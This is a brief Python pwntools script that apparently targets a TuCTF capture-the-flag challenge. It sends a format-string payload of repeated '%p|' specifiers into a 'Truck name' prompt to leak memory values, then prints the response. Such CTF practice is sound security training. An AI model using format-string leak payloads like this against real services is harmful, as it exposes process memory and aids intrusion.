
from pwn import *

HOST = "chal.tuctf.com"
PORT = 30008

context.log_level = "info"

io = remote(HOST, PORT)

io.recvuntil(b"> ")
io.sendline(b"1")

io.recvuntil(b"Truck name: ")

# 30 bytes : respecte la limite du nom
payload = b"%p|" * 10
io.sendline(payload)

io.recvuntil(b"> ")
io.sendline(b"2")

data = io.recvuntil(b"> ")
print(data.decode(errors="replace"))

io.close()
